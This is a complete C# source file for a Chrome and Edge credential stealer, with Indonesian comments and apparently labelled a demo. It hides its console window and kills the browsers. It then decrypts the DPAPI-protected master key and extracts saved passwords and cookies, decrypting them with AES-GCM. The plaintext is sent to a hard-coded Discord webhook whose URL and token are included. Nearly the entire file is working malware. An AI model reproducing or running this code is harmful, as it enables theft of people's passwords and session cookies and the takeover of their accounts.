using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Net;
using System.Security.Cryptography;
using System.Text;
using System.Threading;
using Newtonsoft.Json;
using Newtonsoft.Json.Linq;
using System.Data.SQLite;
using Org.BouncyCastle.Crypto.Engines;
using Org.BouncyCastle.Crypto.Modes;
using Org.BouncyCastle.Crypto.Parameters;

namespace ChromeStealerDemoCombined
{
    class Program
    {
        // GANTI DENGAN WEBHOOK DISCORD KAMU SENDIRI
        private static readonly string WebhookUrl = "https://discord.com/api/webhooks/1474416812723798108/GcGyT2YjAUS-pgY8ZAeyYBptD2rJZtdKPZKRQdDUvPSITNrO3LTmveDkGEIywqswxcDr";

        [STAThread]
        static void Main(string[] args)
        {
            // Suppress console window kalau dijalankan tanpa debugger (lebih stealth)
            if (!Debugger.IsAttached)
            {
                Console.WindowHeight = 1;
                Console.WindowWidth = 1;
                Console.BufferHeight = 1;
                Console.BufferWidth = 1;
            }

            ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12;

            try
            {
                SendToWebhook("**DEMO MALWARE - Chrome Stealer + Decrypt START**");

                // 1. Matikan browser supaya file tidak terkunci
                KillBrowsers();

                // 2. Ambil master key dari Local State (DPAPI decrypt di sini)
                byte[] masterKey = GetMasterKey();
                if (masterKey == null)
                {
                    SendToWebhook("❌ Gagal ambil master key (Local State).");
                    return;
                }

                // 3. Kumpulkan data yang didekripsi
                var stolenData = new Dictionary<string, object>
                {
                    ["timestamp"] = DateTime.UtcNow.ToString("o"),
                    ["passwords"] = new List<object>(),
                    ["cookies"] = new List<object>()
                };

                // Path dasar Chrome & Edge
                string appData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                string[] userDataPaths = {
                    Path.Combine(appData, @"Google\Chrome\User Data"),
                    Path.Combine(appData, @"Microsoft\Edge\User Data")
                };

                foreach (var userDataPath in userDataPaths)
                {
                    if (!Directory.Exists(userDataPath)) continue;

                    // Ambil dari Default profile (bisa ditambah loop profile lain nanti)
                    string profilePath = Path.Combine(userDataPath, "Default");

                    // Cookies
                    string cookiesPath = Path.Combine(profilePath, @"Network\Cookies");
                    if (File.Exists(cookiesPath))
                    {
                        var cookies = ExtractAndDecryptCookies(cookiesPath, masterKey);
                        ((List<object>)stolenData["cookies"]).AddRange(cookies);
                    }

                    // Passwords
                    string loginPath = Path.Combine(profilePath, "Login Data");
                    if (File.Exists(loginPath))
                    {
                        var passwords = ExtractAndDecryptPasswords(loginPath, masterKey);
                        ((List<object>)stolenData["passwords"]).AddRange(passwords);
                    }
                }

                // Kirim hasil plaintext
                string jsonResult = JsonConvert.SerializeObject(stolenData, Formatting.Indented);
                string truncated = jsonResult.Length > 1900 ? jsonResult.Substring(0, 1900) + "..." : jsonResult;
                SendToWebhook("**HASIL DECRYPT LANGSUNG DI MESIN TARGET (DEMO)**:\n```json\n" + truncated + "\n```");

                SendToWebhook("**DEMO SELESAI** - Data plaintext berhasil diekstrak & dikirim");
            }
            catch (Exception ex)
            {
                SendToWebhook("**FATAL ERROR (DEMO)**: " + ex.Message);
            }
        }

        static void KillBrowsers()
        {
            string[] names = { "chrome", "msedge" };
            foreach (var name in names)
            {
                foreach (var proc in Process.GetProcessesByName(name))
                {
                    try { proc.Kill(); proc.WaitForExit(2000); } catch { }
                }
            }
            Thread.Sleep(3000);
        }

        static byte[] GetMasterKey()
        {
            string localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string[] localStatePaths = {
                Path.Combine(localAppData, @"Google\Chrome\User Data\Local State"),
                Path.Combine(localAppData, @"Microsoft\Edge\User Data\Local State")
            };

            foreach (var path in localStatePaths)
            {
                if (!File.Exists(path)) continue;

                try
                {
                    string json = File.ReadAllText(path);
                    var localState = JObject.Parse(json);
                    string encKeyB64 = localState["os_crypt"]?["encrypted_key"]?.ToString();

                    if (string.IsNullOrEmpty(encKeyB64)) continue;

                    byte[] encKey = Convert.FromBase64String(encKeyB64);
                    if (Encoding.ASCII.GetString(encKey, 0, 5) != "DPAPI") continue;

                    byte[] dpapiBlob = encKey.Skip(5).ToArray();
                    return ProtectedData.Unprotect(dpapiBlob, null, DataProtectionScope.CurrentUser);
                }
                catch { }
            }
            return null;
        }

        static List<object> ExtractAndDecryptCookies(string dbPath, byte[] masterKey)
        {
            var list = new List<object>();
            string tempDb = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString() + ".db");

            try
            {
                File.Copy(dbPath, tempDb, true);

                using (var conn = new SQLiteConnection($"Data Source={tempDb};Version=3;"))
                {
                    conn.Open();
                    using (var cmd = new SQLiteCommand("SELECT host_key, name, encrypted_value FROM cookies LIMIT 150", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            string host = reader.GetString(0);
                            string name = reader.GetString(1);
                            byte[] encValue = (byte[])reader[2];

                            string value = DecryptValue(encValue, masterKey);
                            if (!string.IsNullOrEmpty(value))
                            {
                                list.Add(new { host, name, value });
                            }
                        }
                    }
                }
            }
            catch { }
            finally { if (File.Exists(tempDb)) File.Delete(tempDb); }

            return list;
        }

        static List<object> ExtractAndDecryptPasswords(string dbPath, byte[] masterKey)
        {
            var list = new List<object>();
            string tempDb = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString() + ".db");

            try
            {
                File.Copy(dbPath, tempDb, true);

                using (var conn = new SQLiteConnection($"Data Source={tempDb};Version=3;"))
                {
                    conn.Open();
                    using (var cmd = new SQLiteCommand("SELECT origin_url, username_value, password_value FROM logins", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            string url = reader.GetString(0);
                            string user = reader.GetString(1);
                            byte[] encPass = (byte[])reader[2];

                            string pass = DecryptValue(encPass, masterKey);
                            if (!string.IsNullOrEmpty(pass))
                            {
                                list.Add(new { url, username = user, password = pass });
                            }
                        }
                    }
                }
            }
            catch { }
            finally { if (File.Exists(tempDb)) File.Delete(tempDb); }

            return list;
        }

        static string DecryptValue(byte[] encryptedValue, byte[] masterKey)
        {
            try
            {
                if (encryptedValue == null || encryptedValue.Length < 15) return null;

                string prefix = Encoding.ASCII.GetString(encryptedValue, 0, 3);
                if (prefix != "v10" && prefix != "v11") return null;

                byte[] nonce = new byte[12];
                Array.Copy(encryptedValue, 3, nonce, 0, 12);

                int ciphertextLen = encryptedValue.Length - 3 - 12 - 16;
                byte[] ciphertext = new byte[ciphertextLen];
                Array.Copy(encryptedValue, 15, ciphertext, 0, ciphertextLen);

                byte[] tag = new byte[16];
                Array.Copy(encryptedValue, encryptedValue.Length - 16, tag, 0, 16);

                var gcm = new GcmBlockCipher(new AesEngine());
                var parameters = new AeadParameters(new KeyParameter(masterKey), 128, nonce, null);
                gcm.Init(false, parameters);

                byte[] plaintext = new byte[ciphertextLen];
                int len = gcm.ProcessBytes(ciphertext, 0, ciphertextLen, plaintext, 0);
                gcm.DoFinal(plaintext, len);

                return Encoding.UTF8.GetString(plaintext);
            }
            catch { return null; }
        }

        static void SendToWebhook(string message)
        {
            try
            {
                using (var client = new WebClient())
                {
                    client.Headers[HttpRequestHeader.ContentType] = "application/json";
                    var payload = new { content = message };
                    client.UploadString(WebhookUrl, JsonConvert.SerializeObject(payload));
                }
            }
            catch { }
        }
    }
}